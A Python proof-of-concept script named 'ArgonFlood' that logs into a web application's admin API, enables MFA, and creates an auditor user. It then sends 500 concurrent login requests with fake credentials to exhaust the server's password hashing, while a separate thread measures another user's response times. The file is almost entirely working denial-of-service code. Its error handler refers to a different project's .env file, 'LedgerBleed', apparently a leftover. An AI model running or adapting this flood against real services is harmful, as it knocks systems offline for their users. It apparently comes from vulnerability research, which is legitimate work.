# === IMPORTS === #

import os
import sys
import time
import pyotp
import httpx
import asyncio
import requests
import threading
import subprocess
from pwn import log
from dotenv import load_dotenv, set_key, unset_key

# === VARIABLES === #

SECRETS = load_dotenv()

# Load env variables to local variables

URL = os.getenv("IP")
ADMIN_MAIL = os.getenv("ADMIN_MAIL")
ADMIN_PASS = os.getenv("ADMIN_PASS")

# === FUNCTIONS === #

def print_banner():
  print("""
\033[94m  █████╗ ██████╗  ██████╗  ██████╗ ███╗   ██╗\033[91m███████╗██╗      ██████╗  ██████╗ ██████╗ \033[0m
\033[94m ██╔══██╗██╔══██╗██╔════╝ ██╔═══██╗████╗  ██║\033[91m██╔════╝██║     ██╔═══██╗██╔═══██╗██╔══██╗\033[0m
\033[94m ███████║██████╔╝██║  ███╗██║   ██║██╔██╗ ██║\033[91m█████╗  ██║     ██║   ██║██║   ██║██║  ██║\033[0m
\033[94m ██╔══██║██╔══██╗██║   ██║██║   ██║██║╚██╗██║\033[91m██╔══╝  ██║     ██║   ██║██║   ██║██║  ██║\033[0m
\033[94m ██║  ██║██║  ██║╚██████╔╝╚██████╔╝██║ ╚████║\033[91m██║     ███████╗╚██████╔╝╚██████╔╝██████╔╝\033[0m
\033[94m ╚═╝  ╚═╝╚═╝  ╚═╝ ╚═════╝  ╚═════╝ ╚═╝  ╚═══╝\033[91m╚═╝     ╚══════╝ ╚═════╝  ╚═════╝ ╚═════╝ \033[0m

                                   \033[95mdesigned by foxploit\033[0m
  """)

def admin_login():
  tokens = []
  admin_progress = log.progress("Trying login on admin account")
  time.sleep(1)
  admin_session = requests.Session()
  r      = admin_session.post(f"http://{URL}:8080/api/login", json={"email": f"{ADMIN_MAIL}", "password": f"{ADMIN_PASS}"})
  if r.status_code == 200:
    csrf = admin_session.cookies.get("gtx_csrf")
    jwt  = admin_session.cookies.get("gtx_session")
    if csrf != None and jwt != None:
      tokens.append(jwt)
      tokens.append(csrf)
      admin_progress.success("\033[92mAdmin Tokens were obtained\033[0m")
    else:
      admin_progress.failure("No Tokens were obtained")
      sys.exit(1)
  else:
    if "MFA_REQUIRED" in r.text:
      TOTP_CODE = os.getenv("TOTP_CODE")
      r           = admin_session.post(f"http://{URL}:8080/api/login", json={"email": f"{ADMIN_MAIL}", "password": f"{ADMIN_PASS}", "totp_code": f"{pyotp.TOTP(TOTP_CODE).now()}"}) # type: ignore
      if r.status_code == 200:
        csrf = admin_session.cookies.get("gtx_csrf")
        jwt  = admin_session.cookies.get("gtx_session")
        if csrf != None and jwt != None:
          tokens.append(jwt)
          tokens.append(csrf)
          admin_progress.success("\033[92mAdmin Tokens were obtained\033[0m")
        else:
          admin_progress.failure("No Tokens were obtained")
          sys.exit(1)
      else:
        admin_progress.failure("Login on admin account failed")
        sys.exit(1)
    else:
      admin_progress.failure("Login on admin account failed")
      sys.exit(1)
  return admin_session, tokens

def create_test_user(admin_session, tokens):
  create_process = log.progress("Creating Auditor Role user")
  time.sleep(1)
  if os.getenv("TOTP") != 'True':
    totp_r = admin_session.post(f"http://{URL}:8080/api/mfa/setup", json={}, headers={"X-CSRF-Token": f"{tokens[1]}"})
    data   = totp_r.json()
    secret = data["secret"]
    set_key("ArgonFlood/.env", "TOTP", f"True")
    os.environ["TOTP"] = "True"
    set_key("ArgonFlood/.env", "TOTP_CODE", f"{secret}")
    os.environ["TOTP_CODE"] = secret
    code   = pyotp.TOTP(secret).now() # type: ignore
    admin_session.post(f"http://{URL}:8080/api/mfa/enable", json={"code": f"{code}"}, headers={"X-CSRF-Token": f"{tokens[1]}"})
    admin_session, tokens = admin_login()
  def check_user_status():
    is_user_created = False
    user_cr = admin_session.get(f"http://{URL}:8080/api/users", headers={"X-CSRF-Token": f"{tokens[1]}"})
    data = user_cr.json()
    for user in data:
      if user["email"] == "argonflooduser@argonflood.com":
        is_user_created = True
        create_process.success("\033[92mUser ArgonFloodUser was created successfully\033[0m")
        break
    return is_user_created
  if check_user_status() != True:
    admin_session.post(f"http://{URL}:8080/api/users", json={"display_name": "ArgonFloodUser", "email": "ArgonFloodUser@ArgonFlood.com", "password": f"{ADMIN_PASS}", "role": "auditor"}, headers={"X-CSRF-Token": f"{tokens[1]}"})
    if check_user_status() != True:
      create_process.failure("Auditor Role user was not created")
      sys.exit(1)

def Argon_Flood():
  argon = log.progress("Executing ArgonFlood PoC")
  stop_event = threading.Event()

  async def DoS_PoC():
    N = 500
    limits = httpx.Limits(max_connections=N, max_keepalive_connections=N)
    timeout = httpx.Timeout(60.0)

    async def attack(client, i):
        email = f"ArgonFlood-{i}@ArgonFlood.com"
        password = f"ArgonFlood-Password-{i}@@##"
        t0 = time.perf_counter()
        r = await client.post(f"http://{URL}:8080/api/login", json={"email": email, "password": password})
        return r.status_code, time.perf_counter() - t0

    async with httpx.AsyncClient(limits=limits, timeout=timeout) as client:
        t0 = time.perf_counter()
        results = await asyncio.gather(*[attack(client, i) for i in range(N)], return_exceptions=True)
        total = time.perf_counter() - t0

    stop_event.set()           # corta el watcher YA
    argon.success(f"\033[92mArgonFlood PoC finished ({total:.2f}s for {N} requests)\033[0m")  # cierra el spinner YA

  def User_Stats():
    argon_session = requests.Session()
    argon_session.post(f"http://{URL}:8080/api/login", json={"email": "ArgonFloodUser@ArgonFlood.com", "password": ADMIN_PASS})
    while not stop_event.is_set():
      try:
        r = argon_session.get(f"http://{URL}:8080/api/me")
        elapsed = r.elapsed.total_seconds()
        if elapsed >= 1:
          log.success(f"User Response Time Stats: \033[92m{r.elapsed.total_seconds():.4f}s\033[0m")
        else:
          log.info(f"User Response Time Stats: {r.elapsed.total_seconds():.4f}s")
      except requests.RequestException as e:
        log.info(f"Error: {e}")
      stop_event.wait(0.5)

  t = threading.Thread(target=User_Stats, daemon=True)
  t.start()
  asyncio.run(DoS_PoC())
  t.join(timeout=2)

if __name__ == "__main__":
  try:
    print_banner()
    admin_session, tokens = admin_login()
    create_test_user(admin_session, tokens)
    Argon_Flood()
  except (KeyError, TypeError):
    log.failure("Previous .env key are present on .env file, the programm will proceed to clean them")
    for k in ("TOTP", "TOTP_CODE"):
        unset_key("LedgerBleed/.env", k)
        os.environ.pop(k, None)
    time.sleep(1)
    SECRETS = load_dotenv()
    admin_session, tokens = admin_login()
    create_test_user(admin_session, tokens)
    Argon_Flood()



